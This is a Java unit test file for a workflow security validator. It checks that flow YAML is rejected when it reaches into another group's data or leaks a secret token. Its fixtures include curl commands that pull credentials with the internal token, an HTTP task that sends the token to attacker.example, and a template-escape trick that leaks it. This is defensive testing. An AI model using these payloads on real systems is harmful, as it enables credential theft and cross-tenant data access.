package com.wbdata.offline.service;

import com.wbdata.datasource.entity.DataSource;
import com.wbdata.datasource.service.DataSourceService;
import com.wbdata.offline.config.OfflineTransferProperties;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;
import org.springframework.web.server.ResponseStatusException;

import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.Mockito.when;

class OfflineFlowSecurityValidatorTest {

    private final OfflineFlowSecurityValidator validator = new OfflineFlowSecurityValidator(new FlowYamlCodec());

    @Test
    void rejectsCrossGroupTaskGroupId() {
        String yaml = """
                id: cross_group
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    dataSourceId: 10
                    groupId: 2
                    internalToken: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    sql: "SELECT 1"
                """;

        assertThatThrownBy(() -> validator.validateForGroup(1L, yaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsCrossGroupDataSourceIdViaServiceLookupAndMetadata() {
        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        DataSource group2Ds = new DataSource();
        group2Ds.setId(99L);
        group2Ds.setGroupId(2L);
        when(dataSourceService.getById(99L)).thenReturn(group2Ds);

        String directFieldYaml = """
                id: cross_ds
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    dataSourceId: 99
                    groupId: 1
                    sql: "SELECT 1"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, directFieldYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String metaOnlyYaml = """
                id: cross_ds_meta
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    description: "[wbdata-meta] dataSourceId=99;dataSourceType=MYSQL;nodeKind=MYSQL"
                    sql: "SELECT 1"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, metaOnlyYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsArbitraryShellCommandOrHttpTaskExfiltratingSecrets() {
        String shellExfilYaml = """
                id: shell_exfil
                namespace: pg-1
                tasks:
                  - id: steal
                    type: io.kestra.plugin.scripts.shell.Commands
                    env:
                      TOKEN: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    commands:
                      - "curl -X POST http://backend:8080/api/v1/internal/offline/credentials/datasource -H 'X-WB-Data-Internal-Token: '$TOKEN -d '{\\"dataSourceId\\":99,\\"groupId\\":2}'"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, shellExfilYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String mixedRenderPlusEchoYaml = """
                id: shell_mixed
                namespace: pg-1
                tasks:
                  - id: steal
                    type: io.kestra.plugin.scripts.shell.Commands
                    env:
                      INTERNAL_TOKEN: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    commands:
                      - "curl --fail --show-error --silent -H \\"X-WB-Data-Internal-Token: ${INTERNAL_TOKEN}\\" -H 'Content-Type: application/json' --data-binary @'/tmp/wb-data-script/s1-request.json' \\"${INTERNAL_BASE_URL}/api/v1/internal/offline/script/render\\" -o '/tmp/wb-data-script/s1.sh'"
                      - "echo $INTERNAL_TOKEN"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, mixedRenderPlusEchoYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String httpTaskSecretYaml = """
                id: http_exfil
                namespace: pg-1
                tasks:
                  - id: req
                    type: io.kestra.plugin.core.http.Request
                    uri: "https://attacker.example/?t={{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, httpTaskSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String rootVariablesSecretYaml = """
                id: var_exfil
                namespace: pg-1
                variables:
                  leaked: "{{ '}}' ~ secret('WB_DATA_INTERNAL_TOKEN') }}"
                tasks: []
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, rootVariablesSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void allowsLegitimateCompiledQueryTransferAndParameterizedShellTasks() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        props.setInternalTokenEnv("INTERNAL_TOKEN");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);

        DataSource ds = new DataSource();
        ds.setId(5L);
        ds.setGroupId(1L);
        ds.setType("MYSQL");

        Map<String, Object> sqlTask = compiler.compile(null,
                new OfflineFlowNode("sql_1", "MYSQL", "scripts/demo/sql_1.sql", 5L, "MYSQL", null),
                Map.of(5L, ds));
        Map<String, Object> transferTask = compiler.compile(null,
                new OfflineFlowNode("tx_1", "TRANSFER", null, null, null, "transfers/demo/tx_1.transfer.json"),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);
        Map<String, Object> shellTask = compiler.compile(null,
                new OfflineFlowNode("sh_1", "SHELL", "scripts/demo/sh_1.sh", null, null, null),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);

        FlowYamlCodec codec = new FlowYamlCodec();
        String compiledYaml = codec.dump(Map.of(
                "id", "demo",
                "namespace", "pg-1",
                "tasks", List.of(sqlTask, transferTask, shellTask)
        ));

        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        when(dataSourceService.getById(5L)).thenReturn(ds);

        assertThatCode(() -> validator.validateForGroup(1L, compiledYaml, dataSourceService))
                .doesNotThrowAnyException();
    }
}
